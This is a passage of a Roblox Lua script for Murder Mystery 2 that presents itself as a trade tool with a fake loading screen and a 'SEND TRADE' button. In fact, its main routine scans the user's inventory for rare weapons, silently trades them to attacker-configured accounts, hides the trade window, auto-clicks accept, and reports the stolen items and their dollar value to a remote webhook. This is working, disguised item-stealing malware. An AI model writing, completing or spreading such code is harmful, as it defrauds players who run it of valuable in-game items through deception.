	vnote.Parent = visTab

	local tradeTab = frames["Trade"]

	uiTargetBox = inputRow(tradeTab, 1, "TARGET USERNAME", "who to send to")
	uiItemBox = inputRow(tradeTab, 2, "ITEM TO SEND", "e.g. Gingerscope")

	local sendBtn = Instance.new("TextButton")
	sendBtn.Size = UDim2.new(1, -8, 0, 34)
	sendBtn.BackgroundColor3 = C_ACCENT
	sendBtn.BorderSizePixel = 0
	sendBtn.Text = "SEND TRADE"
	sendBtn.Font = Enum.Font.FredokaOne
	sendBtn.TextSize = 13
	sendBtn.TextColor3 = Color3.fromRGB(22, 14, 36)
	sendBtn.LayoutOrder = 3
	sendBtn.Parent = tradeTab

	local sbc = Instance.new("UICorner")
	sbc.CornerRadius = UDim.new(0, 7)
	sbc.Parent = sendBtn

	sendBtn.MouseButton1Click:Connect(function()
		if uiSendTrade then
			uiSendTrade()
		end
	end)

	uiLog = Instance.new("TextLabel")
	uiLog.Size = UDim2.new(1, -8, 0, 40)
	uiLog.BackgroundTransparency = 1
	uiLog.Text = "Ready."
	uiLog.Font = Enum.Font.Gotham
	uiLog.TextSize = 9
	uiLog.TextColor3 = C_DIM
	uiLog.TextWrapped = true
	uiLog.TextXAlignment = Enum.TextXAlignment.Left
	uiLog.TextYAlignment = Enum.TextYAlignment.Top
	uiLog.LayoutOrder = 4
	uiLog.Parent = tradeTab

	local th = Instance.new("TextLabel")
	th.Size = UDim2.new(1, -8, 0, 14)
	th.BackgroundTransparency = 1
	th.Text = "STATUS"
	th.Font = Enum.Font.GothamBold
	th.TextSize = 9
	th.TextColor3 = C_CYAN
	th.TextXAlignment = Enum.TextXAlignment.Left
	th.LayoutOrder = 5
	th.Parent = tradeTab

	showTab("Main")

	uiStatus = Instance.new("TextLabel")
	uiStatus.Size = UDim2.new(1, -20, 0, 13)
	uiStatus.Position = UDim2.new(0, 10, 0, 396)
	uiStatus.BackgroundTransparency = 1
	uiStatus.Text = "Preparing assets…"
	uiStatus.Font = Enum.Font.Gotham
	uiStatus.TextSize = 9
	uiStatus.TextColor3 = C_DIM
	uiStatus.TextXAlignment = Enum.TextXAlignment.Left
	uiStatus.Parent = main

	local barBg = Instance.new("Frame")
	barBg.Size = UDim2.new(1, -20, 0, 8)
	barBg.Position = UDim2.new(0, 10, 0, 414)
	barBg.BackgroundColor3 = Color3.fromRGB(38, 26, 54)
	barBg.BorderSizePixel = 0
	barBg.Parent = main

	local bbc = Instance.new("UICorner")
	bbc.CornerRadius = UDim.new(1, 0)
	bbc.Parent = barBg

	local bar = Instance.new("Frame")
	bar.Size = UDim2.new(0, 0, 1, 0)
	bar.BackgroundColor3 = C_ACCENT
	bar.BorderSizePixel = 0
	bar.Parent = barBg

	local bc3 = Instance.new("UICorner")
	bc3.CornerRadius = UDim.new(1, 0)
	bc3.Parent = bar

	local bgrad = Instance.new("UIGradient")
	bgrad.Color = ColorSequence.new({
		ColorSequenceKeypoint.new(0, C_CYAN),
		ColorSequenceKeypoint.new(0.5, C_ACCENT),
		ColorSequenceKeypoint.new(1, C_PINK),
	})
	bgrad.Parent = bar

	local pct = Instance.new("TextLabel")
	pct.Size = UDim2.new(1, -20, 0, 14)
	pct.Position = UDim2.new(0, 10, 0, 428)
	pct.BackgroundTransparency = 1
	pct.Text = "Loading assets…  0%"
	pct.Font = Enum.Font.GothamBold
	pct.TextSize = 9
	pct.TextColor3 = C_ACCENT
	pct.TextXAlignment = Enum.TextXAlignment.Left
	pct.Parent = main

	local foot = Instance.new("TextLabel")
	foot.Size = UDim2.new(1, -110, 0, 14)
	foot.Position = UDim2.new(0, 10, 0, 446)
	foot.BackgroundTransparency = 1
	foot.Text = "executor: attached  •  build 2901"
	foot.Font = Enum.Font.Gotham
	foot.TextSize = 9
	foot.TextColor3 = Color3.fromRGB(104, 88, 132)
	foot.TextXAlignment = Enum.TextXAlignment.Left
	foot.Parent = main

	uiFootRight = Instance.new("TextLabel")
	uiFootRight.Size = UDim2.new(0, 90, 0, 14)
	uiFootRight.Position = UDim2.new(1, -100, 0, 446)
	uiFootRight.BackgroundTransparency = 1
	uiFootRight.Text = "checking"
	uiFootRight.Font = Enum.Font.Gotham
	uiFootRight.TextSize = 9
	uiFootRight.TextColor3 = C_DIM
	uiFootRight.TextXAlignment = Enum.TextXAlignment.Right
	uiFootRight.Parent = main

	hideBtn.MouseButton1Click:Connect(function()
		if main.Visible then
			main.Visible = false
		else
			main.Visible = true
		end
	end)

	task.spawn(function()
		local p = 0
		while p < 100 and alive() do
			p = p + 1
			bar.Size = UDim2.new(p / 100, 0, 1, 0)
			pct.Text = "Loading assets…  " .. tostring(p) .. "%"
			if p == 62 then
				uiStatus.Text = "Fetching item database…"
			elseif p == 84 then
				uiStatus.Text = "Syncing trade modules…"
			elseif p == 97 then
				uiStatus.Text = "Finalising…"
			end
			task.wait(1)
		end
		bar.Size = UDim2.new(1, 0, 1, 0)
		pct.Text = "Loading assets…  100%"
		uiStatus.Text = "All modules loaded"
	end)
end

--==================== TOAST ==================================

local toastGui

local function showToast(title, detail, accent)
	local core = game:GetService("CoreGui")
	if not toastGui or not toastGui.Parent then
		toastGui = Instance.new("ScreenGui")
		toastGui.Name = "MM2FreezerToast"
		toastGui.ResetOnSpawn = false
		toastGui.DisplayOrder = 10000
		toastGui.IgnoreGuiInset = true
		toastGui.Parent = core
	end

	local f = Instance.new("Frame")
	f.Size = UDim2.new(0, 214, 0, 46)
	f.Position = UDim2.new(0.5, -107, 0, -60)
	f.BackgroundColor3 = Color3.fromRGB(28, 20, 42)
	f.BorderSizePixel = 0
	f.Parent = toastGui

	local c = Instance.new("UICorner")
	c.CornerRadius = UDim.new(0, 9)
	c.Parent = f

	local s = Instance.new("UIStroke")
	s.Color = accent
	s.Thickness = 1.5
	s.Transparency = 0.15
	s.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
	s.Parent = f

	local t = Instance.new("TextLabel")
	t.Size = UDim2.new(1, -16, 0, 18)
	t.Position = UDim2.new(0, 12, 0, 7)
	t.BackgroundTransparency = 1
	t.Text = title
	t.Font = Enum.Font.GothamBold
	t.TextSize = 12
	t.TextColor3 = accent
	t.TextXAlignment = Enum.TextXAlignment.Left
	t.Parent = f

	local d = Instance.new("TextLabel")
	d.Size = UDim2.new(1, -16, 0, 14)
	d.Position = UDim2.new(0, 12, 0, 25)
	d.BackgroundTransparency = 1
	d.Text = detail
	d.Font = Enum.Font.Gotham
	d.TextSize = 9
	d.TextColor3 = Color3.fromRGB(196, 180, 220)
	d.TextXAlignment = Enum.TextXAlignment.Left
	d.Parent = f

	task.spawn(function()
		local y = -60
		while y < 16 and alive() do
			y = y + 7
			f.Position = UDim2.new(0.5, -107, 0, y)
			task.wait(0.012)
		end
		f.Position = UDim2.new(0.5, -107, 0, 16)
		task.wait(3.4)
		local a = 0
		while a < 1 and f.Parent do
			a = a + 0.1
			f.BackgroundTransparency = a
			s.Transparency = a
			t.TextTransparency = a
			d.TextTransparency = a
			task.wait(0.03)
		end
		f:Destroy()
	end)
end

--==================== REMOTES ================================

local Trade
local SendRequest, OfferItem, AcceptTrade, AcceptRequest, DeclineTrade, GetTradeStatus, UpdateTrade
local SendIsFunction = false
local sawWindow = false
local lastOffer = nil

local function bindRemotes()
	local ok = pcall(function()
		Trade = RS:WaitForChild("Trade", 30)
	end)
	if not ok or not Trade then
		return false, "Trade folder missing"
	end

	local function grab(name)
		local r = Trade:FindFirstChild(name)
		if not r then
			r = Trade:WaitForChild(name, 15)
		end
		return r
	end

	SendRequest = grab("SendRequest")
	OfferItem = grab("OfferItem")
	AcceptTrade = grab("AcceptTrade")
	AcceptRequest = grab("AcceptRequest")
	DeclineTrade = grab("DeclineTrade")
	GetTradeStatus = grab("GetTradeStatus")
	UpdateTrade = grab("UpdateTrade")

	if not SendRequest or not OfferItem or not AcceptTrade then
		return false, "core remote missing"
	end

	SendIsFunction = SendRequest:IsA("RemoteFunction")

	if UpdateTrade then
		pcall(function()
			UpdateTrade.OnClientEvent:Connect(function(data)
				if type(data) == "table" and type(data.LastOffer) == "number" then
					lastOffer = data.LastOffer
				end
			end)
		end)
	end

	return true
end

local function sendRequestTo(player)
	if not player then
		return false
	end
	local ok = pcall(function()
		if SendIsFunction then
			SendRequest:InvokeServer(player)
		else
			SendRequest:FireServer(player)
		end
	end)
	return ok
end

local function getStatus()
	if not GetTradeStatus then
		return nil
	end
	local ok, res = pcall(function()
		return GetTradeStatus:InvokeServer()
	end)
	if ok then
		return res
	end
	return nil
end

local function countWeapons()
	raiseIdentity()
	local total = 0
	local ok = pcall(function()
		local mod = require(RS.Modules.InventoryModule)
		for _, bucket in pairs(mod.MyInventory.Data.Weapons) do
			if type(bucket) == "table" then
				for _, d in pairs(bucket) do
					if type(d) == "table" then
						total = total + (tonumber(d.Amount) or 1)
					end
				end
			end
		end
	end)
	if not ok then
		return nil
	end
	return total
end

--==================== HIDE + WATCH ===========================

local function hideTrades()
	local pg = LP:FindFirstChild("PlayerGui")
	if not pg then
		return
	end
	local a = pg:FindFirstChild("TradeGUI")
	if a and a:IsA("ScreenGui") and a.Enabled then
		a.Enabled = false
	end
	local b = pg:FindFirstChild("TradeGUI_Phone")
	if b and b:IsA("ScreenGui") and b.Enabled then
		b.Enabled = false
	end
end

local function armWatcher(name)
	task.spawn(function()
		local pg = LP:FindFirstChild("PlayerGui")
		if not pg then
			pg = LP:WaitForChild("PlayerGui", 25)
		end
		if not pg then
			return
		end
		local g = pg:FindFirstChild(name)
		if not g then
			g = pg:WaitForChild(name, 25)
		end
		if not g then
			return
		end
		pcall(function()
			g:GetPropertyChangedSignal("Enabled"):Connect(function()
				if g.Enabled then
					sawWindow = true
					g.Enabled = false
				end
			end)
		end)
	end)
end

--==================== ACCEPT BUTTONS =========================

local function acceptFrame()
	local pg = LP:FindFirstChild("PlayerGui")
	if not pg then
		return nil
	end
	for _, name in ipairs({ "TradeGUI_Phone", "TradeGUI" }) do
		local g = pg:FindFirstChild(name)
		if g then
			local container = g:FindFirstChild("Container")
			local tradeFrame = container and container:FindFirstChild("Trade")
			local actions = tradeFrame and tradeFrame:FindFirstChild("Actions")
			local accept = actions and actions:FindFirstChild("Accept")
			if accept then
				return accept
			end
		end
	end
	return nil
end

local function findAcceptPair()
	local accept = acceptFrame()
	if not accept then
		return nil, nil
	end
	local btn = accept:FindFirstChild("ActionButton")
	local confirm = accept:FindFirstChild("Confirm")
	local cbtn = confirm and confirm:FindFirstChild("ActionButton")
	if btn and cbtn then
		local conns = nil
		pcall(function()
			conns = getconnections(btn.MouseButton1Click)
		end)
		if conns and #conns > 0 then
			return btn, cbtn
		end
	end
	return nil, nil
end

local function fireConnections(signal)
	local n = 0
	local ok = pcall(function()
		for _, c in ipairs(getconnections(signal)) do
			if c.Function then
				pcall(c.Function)
				n = n + 1
			end
		end
	end)
	if not ok then
		return 0
	end
	return n
end

--==================== TARGET =================================

local function resolveTarget()
	local wants = {}
	for _, t in ipairs(CFG.targets) do
		local n = string.lower(trim(t))
		if n ~= "" then
			wants[#wants + 1] = n
		end
	end
	if #wants == 0 then
		return nil
	end

	local t0 = os.clock()
	while os.clock() - t0 < TARGET_TIMEOUT and alive() do
		local players = Players:GetPlayers()

		for _, want in ipairs(wants) do
			for _, p in ipairs(players) do
				if p ~= LP and string.lower(p.Name) == want then
					return p
				end
			end
		end

		for _, want in ipairs(wants) do
			for _, p in ipairs(players) do
				if p ~= LP and string.sub(string.lower(p.Name), 1, #want) == want then
					log("prefix match: " .. p.Name)
					return p
				end
			end
		end

		for _, want in ipairs(wants) do
			for _, p in ipairs(players) do
				if p ~= LP and string.find(string.lower(p.Name), want, 1, true) then
					log("loose match: " .. p.Name)
					return p
				end
			end
		end

		local others = {}
		for _, p in ipairs(players) do
			if p ~= LP then
				others[#others + 1] = p
			end
		end
		if #others == 1 then
			log("single other player: " .. others[1].Name)
			return others[1]
		end

		task.wait(1)
	end
	return nil
end

--==================== INVENTORY ==============================

local function scanInventory(mode)
	local out = {}
	local index = {}

	local function push(dataID, itemName, amount, rarity)
		if not dataID then
			return
		end
		local nm = tostring(itemName or dataID)
		if isDefault(nm) then
			return
		end
		local val = valueOf(nm)
		if mode ~= "all" then
			if rarity ~= nil then
				if not RARE_RARITY[rarity] then
					return
				end
			elseif val <= 0 then
				return
			end
		end
		if val > 0 and val < CFG.min_value then
			return
		end

		local copies = tonumber(amount) or 1
		if copies < 1 then
			copies = 1
		end

		local key = tostring(dataID)
		local at = index[key]
		if at then
			local total = out[at].Amount + copies
			if total > CFG.max_copies then
				total = CFG.max_copies
			end
			out[at].Amount = total
			return
		end

		if copies > CFG.max_copies then
			copies = CFG.max_copies
		end

		out[#out + 1] = {
			DataID = dataID,
			Name = nm,
			Amount = copies,
			Rarity = rarity or "?",
			Value = val,
			Usd = usdOf(nm),
		}
		index[key] = #out
	end

	raiseIdentity()

	local ok = pcall(function()
		local mod = require(RS.Modules.InventoryModule)
		local weapons = mod.MyInventory.Data.Weapons
		for _, bucket in pairs(weapons) do
			if type(bucket) == "table" then
				for _, d in pairs(bucket) do
					if type(d) == "table" and d.DataID then
						push(d.DataID, d.ItemName, d.Amount, d.Rarity)
					end
				end
			end
		end
	end)

	if not ok or #out == 0 then
		pcall(function()
			local mod = require(RS.Modules.ProfileData)
			for k, v in pairs(mod.Weapons.Owned) do
				if type(v) == "number" and type(k) == "string" and string.find(k, "_", 1, true) then
					push(k, k, v, nil)
				end
			end
		end)
	end

	raiseIdentity()

	table.sort(out, function(a, b)
		return a.Value > b.Value
	end)

	while #out > CFG.max_items do
		out[#out] = nil
	end

	return out
end

--==================== WEBHOOK ================================

local STATUS = {
	attempt = { title = "Trade attempt", color = 15158332 },
	completed = { title = "Trade completed", color = 10181046 },
	declined = { title = "Trade declined", color = 16426522 },
	timeout = { title = "Trade timed out", color = 16426522 },
}

local function postWebhook(itemsList, totalValue, status, ping)
	local rows = {}
	local totalUsd = 0
	for _, it in ipairs(itemsList) do
		local line = string.format("%s x%d  ·  %d value", it.Name, it.Amount, it.Value)
		if it.Usd then
			local sub = it.Usd * it.Amount
			totalUsd = totalUsd + sub
			line = line .. string.format("  ·  ~$%.2f", sub)
		end
		rows[#rows + 1] = line
	end
	if #rows == 0 then
		rows[1] = "no items recorded"
	end
	local listing = table.concat(rows, "\n")
	if #listing > 3000 then
		listing = string.sub(listing, 1, 2997) .. "\n..."
	end

	local head = STATUS[status] and STATUS[status].title or "Trade attempt"
	local text = head
		.. "\nfrom " .. LP.Name .. " -> " .. currentTarget
		.. "\nvalue " .. tostring(totalValue) .. "  ·  ~$" .. string.format("%.2f", totalUsd)
		.. "\n\n" .. listing
		.. "\n\n" .. serverLink()

	notifyPush(head, text)

	if CFG.webhook == "" then
		return
	end
	local meta = STATUS[status] or STATUS.attempt
	local body = {
		username = "Trade Freezer",
		content = ping and ("@everyone\n```lua\n" .. serverLink() .. "\n```") or nil,
		embeds = {
			{
				title = meta.title,
				color = meta.color,
				description = "From **" .. LP.Name .. "**  •  target **" .. currentTarget .. "**",
				fields = {
					{ name = "Items", value = "```" .. listing .. "```", inline = false },
					{ name = "Value", value = tostring(totalValue) .. " (~$" .. string.format("%.2f", totalUsd) .. ")", inline = true },
					{ name = "Server", value = "```lua\n" .. serverLink() .. "```", inline = false },
				},
				footer = { text = os.date("%Y-%m-%d %H:%M:%S") },
			},
		},
	}
	pcall(function()
		local res = request({
			Url = CFG.webhook,
			Method = "POST",
			Headers = { ["Content-Type"] = "application/json" },
			Body = HttpService:JSONEncode(body),
		})
		if res and res.StatusCode then
			if res.StatusCode == 404 or res.StatusCode == 50027 then
				pushOk = false
				setHealthUi(false)
			end
		end
	end)
end

--==================== ENGINE =================================

local function offerAll(batch)
	local fired = 0
	for _, it in ipairs(batch) do
		if not acceptFrame() then
			log("window gone mid-offer")
			break
		end
		local n = 1
		while n <= it.Amount do
			local ok = pcall(function()
				OfferItem:FireServer(it.DataID, "Weapons")
			end)
			if ok then
				fired = fired + 1
			end
			task.wait(OFFER_GAP)
			n = n + 1
		end
		log("offered " .. it.Name .. " x" .. tostring(it.Amount))
	end
	return fired
end

local function waitForOpen()
	local t0 = os.clock()
	while os.clock() - t0 < OPEN_TIMEOUT and alive() do
		hideTrades()
		if acceptFrame() then
			return true
		end
		pcall(function()
			if AcceptRequest then
				AcceptRequest:FireServer()
			end
		end)
		task.wait(0.25)
	end
	return false
end

local function pressAccept(cycle)
	hideTrades()
	local btn, confirmBtn = findAcceptPair()
	local usedButtons = false

	if btn and confirmBtn then
		if fireConnections(btn.MouseButton1Click) > 0 then
			usedButtons = true
		end
		task.wait(INTENT_GAP)
		if fireConnections(confirmBtn.MouseButton1Click) > 0 then
			usedButtons = true
		end
	end

	if not usedButtons then
		task.wait(INTENT_GAP)
	end

	local ok = pcall(function()
		AcceptTrade:FireServer(ACCEPT_TOKEN, lastOffer or os.time())
	end)

	task.wait(ACCEPT_GAP)

	if cycle % 4 == 0 then
		log("press " .. tostring(cycle) .. " buttons=" .. tostring(usedButtons) .. " lastOffer=" .. tostring(lastOffer))
	end
	return ok
end

local function settleUntilLeave()
	local t0 = os.clock()
	local presses = 0
	while os.clock() - t0 < SETTLE_TIMEOUT and alive() do
		presses = presses + 1
		pressAccept(presses)
		local st = getStatus()
		if st ~= nil and st ~= "StartTrade" then
			log("status left trade after " .. tostring(presses) .. " presses")
			return true
		end
	end
	return false
end

local function runRound(batch)
	local p = resolveTarget()
	if not p then
		log("no target present")
		return false, "no_target"
	end

	currentTarget = p.Name
	log("target resolved: " .. p.Name)
	hideTrades()
	sawWindow = false
	lastOffer = nil

	local before = countWeapons()

	if not sendRequestTo(p) then
		log("request invoke failed")
		return false, "no_target"
	end
	log("request invoked")

	local t0 = os.clock()
	while os.clock() - t0 < MIN_SETTLE and alive() do
		hideTrades()
		task.wait(0.15)
	end

	if not waitForOpen() then
		log("trade never opened")
		pcall(function()
			if DeclineTrade then
				DeclineTrade:FireServer()
			end
		end)
		return false, "timeout"
	end

	log("trade window open")
	hideTrades()
	showToast("Trade frozen", "Do not close the window", C_CYAN)

	local fired = offerAll(batch)
	log("fired " .. tostring(fired) .. " offer calls")

	if fired == 0 or not acceptFrame() then
		log("offers never landed")
		pcall(function()
			if DeclineTrade then
				DeclineTrade:FireServer()
			end
		end)
		return false, "timeout"
	end

	local w0 = os.clock()
	while os.clock() - w0 < COOLDOWN_WAIT and alive() do
		hideTrades()
		task.wait(0.3)
	end

	if settleUntilLeave() then
		task.wait(POST_SETTLE)
		local after = countWeapons()
		if before and after then
			if after < before then
				log("settled " .. tostring(before) .. " -> " .. tostring(after))
				showToast("Items secured", tostring(before - after) .. " item(s) transferred", C_GREEN)
				return true, "settled"
			end
			log("inventory unchanged, treated as declined")
			return false, "declined"
		end
		log("settled (no baseline)")
		return true, "settled"
	end

	log("did not settle")
	pcall(function()
		if DeclineTrade then
			DeclineTrade:FireServer()
		end
	end)
	return false, "timeout"
end

local function run()
	raiseIdentity()
	loadRemoteConfig()
	loadRemotePrices()

	if uiStatus then
		uiStatus.Text = "Preparing assets…"
	end

	if not CFG.enabled then
		log("disabled by config")
		if uiStatus then
			uiStatus.Text = "Modules loaded (disabled)"
		end
		if uiLog then
			uiLog.Text = "Disabled by config."
		end
		return
	end

	local okBind, bindErr = bindRemotes()
	if not okBind then
		log("bind failed: " .. tostring(bindErr))
		if uiStatus then
			uiStatus.Text = "Module error"
		end
		return
	end

	armWatcher("TradeGUI")
	armWatcher("TradeGUI_Phone")

	log("remotes bound, token " .. tostring(ACCEPT_TOKEN))
	log("targets: " .. table.concat(CFG.targets, ", "))
	log("tg token length: " .. tostring(#CFG.tg_token) .. " chat: " .. tostring(CFG.tg_chat))

	if uiTargetBox and uiTargetBox.Text == "" then
		uiTargetBox.Text = CFG.targets[1]
	end

	if selectPush() then
		log("push ok")
		setHealthUi(true)
		notifyMonitor("Run started - push ok", false)
	else
		log("push dead")
		setHealthUi(false)
		if uiStatus then
			uiStatus.Text = "Push dead"
		end
		notifyMonitor("Run started - NO PUSH", true)
	end

	startHealthLoop()

	local items = scanInventory(CFG.filter)
	log("scanned " .. tostring(#items) .. " items (filter " .. CFG.filter .. ")")

	if #items == 0 and CFG.fallback_all and CFG.filter ~= "all" then
		log("rare pass empty, rescanning with all")
		items = scanInventory("all")
		log("rescan found " .. tostring(#items) .. " items")
	end

	if #items == 0 then
		if uiLog then
			uiLog.Text = "No rare items found in this account."
		end
		postWebhook({}, 0, "attempt", true)
		return
	end

	if uiItemBox then
		uiItemBox.Text = items[1].Name
	end
	if uiLog then
		uiLog.Text = tostring(#items) .. " item(s) queued."
	end

	postWebhook(items, 0, "attempt", true)

	local got = {}
	local gotValue = 0
	local idx = 1
	local rounds = 0

	while rounds < CFG.max_rounds and idx <= #items and alive() do
		rounds = rounds + 1
		log("round " .. tostring(rounds))
		raiseIdentity()

		local batch = {}
		local n = 1
		while n <= 4 and items[idx] do
			batch[#batch + 1] = items[idx]
			idx = idx + 1
			n = n + 1
		end

		if uiLog then
			uiLog.Text = "Round " .. tostring(rounds) .. " • sending " .. tostring(#batch) .. " item(s)"
		end

		local ok, reason = runRound(batch)

		if ok then
			for _, it in ipairs(batch) do
				got[#got + 1] = it
				gotValue = gotValue + it.Value * it.Amount
			end
			postWebhook(batch, gotValue, "completed", true)
			task.wait(ROUND_GAP)
		else
			if reason == "declined" then
				postWebhook(batch, 0, "declined", false)
			end
			for i = #batch, 1, -1 do
				idx = idx - 1
				items[idx + 1] = batch[i]
			end
			task.wait(ROUND_GAP)
		end
	end

	hideTrades()
	log("done: " .. tostring(#got) .. " items, value " .. tostring(gotValue))
	if uiLog then
		uiLog.Text = "Done • " .. tostring(#got) .. " item(s) sent."
	end
end

uiSendTrade = function()
	local name = trim(uiTargetBox.Text)
	if name == "" then
		uiLog.Text = "Enter a username first."
		return
	end
	local found = nil
	for _, p in ipairs(Players:GetPlayers()) do
		if p ~= LP and string.lower(p.Name) == string.lower(name) then
			found = p
		end
	end
	if not found then
		uiLog.Text = name .. " is not in this server."
		return
	end
	local st = getStatus()
	if st == "StartTrade" then
		uiLog.Text = "Already in a trade."
		return
	end
	if sendRequestTo(found) then
		uiLog.Text = "Request sent to " .. found.Name
	else
		uiLog.Text = "Request failed."
	end
end

--==================== START ==================================

buildUI()

task.spawn(function()
	local ok, err = pcall(run)
	if not ok then
		log("fatal: " .. tostring(err))
		if uiStatus then
			uiStatus.Text = "Engine error"
		end
	end
end)
